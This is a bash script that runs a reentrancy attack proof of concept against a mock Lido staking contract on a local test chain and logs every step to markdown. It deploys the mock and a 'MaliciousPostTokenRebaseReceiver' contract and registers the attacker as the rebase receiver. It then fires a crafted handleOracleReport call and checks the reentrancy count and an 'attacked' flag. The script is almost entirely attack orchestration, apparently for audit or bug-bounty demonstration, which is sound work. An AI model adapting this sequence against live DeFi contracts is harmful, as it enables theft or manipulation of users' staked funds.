#!/bin/bash

# Complete Attack Execution with Full Terminal Logs
# This script runs the entire attack sequence and captures all output

OUTPUT_FILE="COMPLETE_ATTACK_EXECUTION_LOG.md"
RPC_URL="http://127.0.0.1:8545"
ORIGIN="0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266"

echo "# Complete Reentrancy Attack Execution Log" > $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "Execution Date: $(date)" >> $OUTPUT_FILE
echo "RPC URL: $RPC_URL" >> $OUTPUT_FILE
echo "Origin Account: $ORIGIN" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Step 1: Deploy MockLido
echo "## STEP 1: Deploy MockLido Contract" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Command:" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "forge create contracts/MockLido.sol:MockLido \\" >> $OUTPUT_FILE
echo "  --rpc-url $RPC_URL \\" >> $OUTPUT_FILE
echo "  --unlocked \\" >> $OUTPUT_FILE
echo "  --from $ORIGIN" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Output:" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE

MOCK_LIDO_OUTPUT=$(forge create contracts/MockLido.sol:MockLido \
  --rpc-url $RPC_URL \
  --unlocked \
  --from $ORIGIN 2>&1)

echo "$MOCK_LIDO_OUTPUT" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Extract deployed address
MOCK_LIDO=$(echo "$MOCK_LIDO_OUTPUT" | grep "Deployed to:" | awk '{print $3}')
echo "Extracted MockLido address: $MOCK_LIDO" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Step 2: Deploy Malicious Contract
echo "## STEP 2: Deploy MaliciousPostTokenRebaseReceiver" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Command:" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "BYTECODE=\$(forge inspect contracts/MaliciousPostTokenRebaseReceiver.sol:MaliciousPostTokenRebaseReceiver bytecode)" >> $OUTPUT_FILE
echo "ARGS=\$(cast abi-encode \"constructor(address)\" $MOCK_LIDO)" >> $OUTPUT_FILE
echo "DATA=\${BYTECODE}\${ARGS:2}" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "cast send \\" >> $OUTPUT_FILE
echo "  --rpc-url $RPC_URL \\" >> $OUTPUT_FILE
echo "  --unlocked \\" >> $OUTPUT_FILE
echo "  --from $ORIGIN \\" >> $OUTPUT_FILE
echo "  --create \"\$DATA\"" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Output:" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE

BYTECODE=$(forge inspect contracts/MaliciousPostTokenRebaseReceiver.sol:MaliciousPostTokenRebaseReceiver bytecode 2>&1)
ARGS=$(cast abi-encode "constructor(address)" $MOCK_LIDO)
DATA=${BYTECODE}${ARGS:2}

MALICIOUS_OUTPUT=$(cast send \
  --rpc-url $RPC_URL \
  --unlocked \
  --from $ORIGIN \
  --create "$DATA" 2>&1)

echo "$MALICIOUS_OUTPUT" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Extract deployed address
MALICIOUS=$(echo "$MALICIOUS_OUTPUT" | grep "contractAddress" | awk '{print $2}')
echo "Extracted Malicious contract address: $MALICIOUS" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Step 3: Register Malicious Contract
echo "## STEP 3: Register Malicious Contract as PostTokenRebaseReceiver" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Command:" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast send $MOCK_LIDO \\" >> $OUTPUT_FILE
echo "  \"setPostTokenRebaseReceiver(address)\" \\" >> $OUTPUT_FILE
echo "  $MALICIOUS \\" >> $OUTPUT_FILE
echo "  --rpc-url $RPC_URL \\" >> $OUTPUT_FILE
echo "  --unlocked \\" >> $OUTPUT_FILE
echo "  --from $ORIGIN" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Output:" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE

REGISTER_OUTPUT=$(cast send $MOCK_LIDO \
  "setPostTokenRebaseReceiver(address)" \
  $MALICIOUS \
  --rpc-url $RPC_URL \
  --unlocked \
  --from $ORIGIN 2>&1)

echo "$REGISTER_OUTPUT" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Step 4: Verify Registration
echo "## STEP 4: Verify Registration" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Command:" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MOCK_LIDO \"postTokenRebaseReceiver()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Output:" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE

VERIFY_OUTPUT=$(cast call $MOCK_LIDO "postTokenRebaseReceiver()" --rpc-url $RPC_URL 2>&1)

echo "$VERIFY_OUTPUT" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Decode the address
DECODED_ADDR=$(cast --to-address $VERIFY_OUTPUT 2>&1)
echo "Decoded address: $DECODED_ADDR" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Step 5: Check Initial State
echo "## STEP 5: Check Initial Protocol State" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Total Pooled Ether:" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MOCK_LIDO \"getTotalPooledEther()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
INITIAL_POOLED=$(cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL 2>&1)
echo "$INITIAL_POOLED" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Total Shares:" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MOCK_LIDO \"getTotalShares()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
INITIAL_SHARES=$(cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL 2>&1)
echo "$INITIAL_SHARES" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Reentrancy Count (Pre-Attack):" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MALICIOUS \"reentrancyCount()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
INITIAL_COUNT=$(cast call $MALICIOUS "reentrancyCount()" --rpc-url $RPC_URL 2>&1)
echo "$INITIAL_COUNT" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Attacked Flag (Pre-Attack):" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MALICIOUS \"attacked()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
INITIAL_ATTACKED=$(cast call $MALICIOUS "attacked()" --rpc-url $RPC_URL 2>&1)
echo "$INITIAL_ATTACKED" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Step 6: Generate Attack Calldata
echo "## STEP 6: Generate Attack Calldata" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Command:" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast calldata \\" >> $OUTPUT_FILE
echo "  \"handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)\" \\" >> $OUTPUT_FILE
echo "  \$(date +%s) 86400 1000 9000000000000000000000 0 0 0 0 \\" >> $OUTPUT_FILE
echo "  7082000000000000000000000 8633000000000000000000000" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Timestamp:" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "$(date +%s)" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Output:" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE

CALLDATA=$(cast calldata \
  "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
  $(date +%s) 86400 1000 9000000000000000000000 0 0 0 0 \
  7082000000000000000000000 8633000000000000000000000)

echo "$CALLDATA" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Step 7: Execute Attack
echo "## STEP 7: Execute Reentrancy Attack" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Command:" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast send $MOCK_LIDO \\" >> $OUTPUT_FILE
echo "  \"handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)\" \\" >> $OUTPUT_FILE
echo "  \$(date +%s) 86400 1000 9000000000000000000000 0 0 0 0 \\" >> $OUTPUT_FILE
echo "  7082000000000000000000000 8633000000000000000000000 \\" >> $OUTPUT_FILE
echo "  --rpc-url $RPC_URL \\" >> $OUTPUT_FILE
echo "  --unlocked \\" >> $OUTPUT_FILE
echo "  --from $ORIGIN" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Output:" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE

ATTACK_OUTPUT=$(cast send $MOCK_LIDO \
  "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
  $(date +%s) 86400 1000 9000000000000000000000 0 0 0 0 \
  7082000000000000000000000 8633000000000000000000000 \
  --rpc-url $RPC_URL \
  --unlocked \
  --from $ORIGIN 2>&1)

echo "$ATTACK_OUTPUT" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Extract transaction hash
TX_HASH=$(echo "$ATTACK_OUTPUT" | grep "transactionHash" | awk '{print $2}')
echo "Transaction Hash: $TX_HASH" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Step 8: Get Full Transaction Receipt
echo "## STEP 8: Retrieve Full Transaction Receipt" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Command:" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast receipt $TX_HASH --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Output:" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE

RECEIPT_OUTPUT=$(cast receipt $TX_HASH --rpc-url $RPC_URL 2>&1)

echo "$RECEIPT_OUTPUT" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Step 9: Verify Attack Success
echo "## STEP 9: Verify Attack Results" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Reentrancy Count (Post-Attack):" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MALICIOUS \"reentrancyCount()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
FINAL_COUNT=$(cast call $MALICIOUS "reentrancyCount()" --rpc-url $RPC_URL 2>&1)
echo "$FINAL_COUNT" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
DECODED_COUNT=$(cast --to-dec $FINAL_COUNT 2>&1)
echo "Decoded: $DECODED_COUNT" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Attacked Flag (Post-Attack):" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MALICIOUS \"attacked()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
FINAL_ATTACKED=$(cast call $MALICIOUS "attacked()" --rpc-url $RPC_URL 2>&1)
echo "$FINAL_ATTACKED" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
DECODED_ATTACKED=$(cast --to-dec $FINAL_ATTACKED 2>&1)
echo "Decoded: $DECODED_ATTACKED (1 = true, 0 = false)" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Total Pooled Ether (Post-Attack):" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MOCK_LIDO \"getTotalPooledEther()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
FINAL_POOLED=$(cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL 2>&1)
echo "$FINAL_POOLED" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

echo "### Total Shares (Post-Attack):" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast call $MOCK_LIDO \"getTotalShares()\" --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
FINAL_SHARES=$(cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL 2>&1)
echo "$FINAL_SHARES" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Step 10: Get Block Info
BLOCK_NUMBER=$(echo "$ATTACK_OUTPUT" | grep "blockNumber" | awk '{print $2}')

echo "## STEP 10: Block Information" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Command:" >> $OUTPUT_FILE
echo '```bash' >> $OUTPUT_FILE
echo "cast block $BLOCK_NUMBER --rpc-url $RPC_URL" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "### Output:" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE

BLOCK_OUTPUT=$(cast block $BLOCK_NUMBER --rpc-url $RPC_URL 2>&1)

echo "$BLOCK_OUTPUT" >> $OUTPUT_FILE
echo '```' >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE

# Summary
echo "## SUMMARY" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "- MockLido Contract: $MOCK_LIDO" >> $OUTPUT_FILE
echo "- Malicious Contract: $MALICIOUS" >> $OUTPUT_FILE
echo "- Attack Transaction: $TX_HASH" >> $OUTPUT_FILE
echo "- Block Number: $BLOCK_NUMBER" >> $OUTPUT_FILE
echo "- Reentrancy Count: $DECODED_COUNT" >> $OUTPUT_FILE
echo "- Attack Successful: $([ \"$DECODED_ATTACKED\" = \"1\" ] && echo \"YES\" || echo \"NO\")" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "---" >> $OUTPUT_FILE
echo "" >> $OUTPUT_FILE
echo "Execution completed at: $(date)" >> $OUTPUT_FILE

echo ""
echo "=============================================="
echo "Attack execution complete!"
echo "Log saved to: $OUTPUT_FILE"
echo "=============================================="

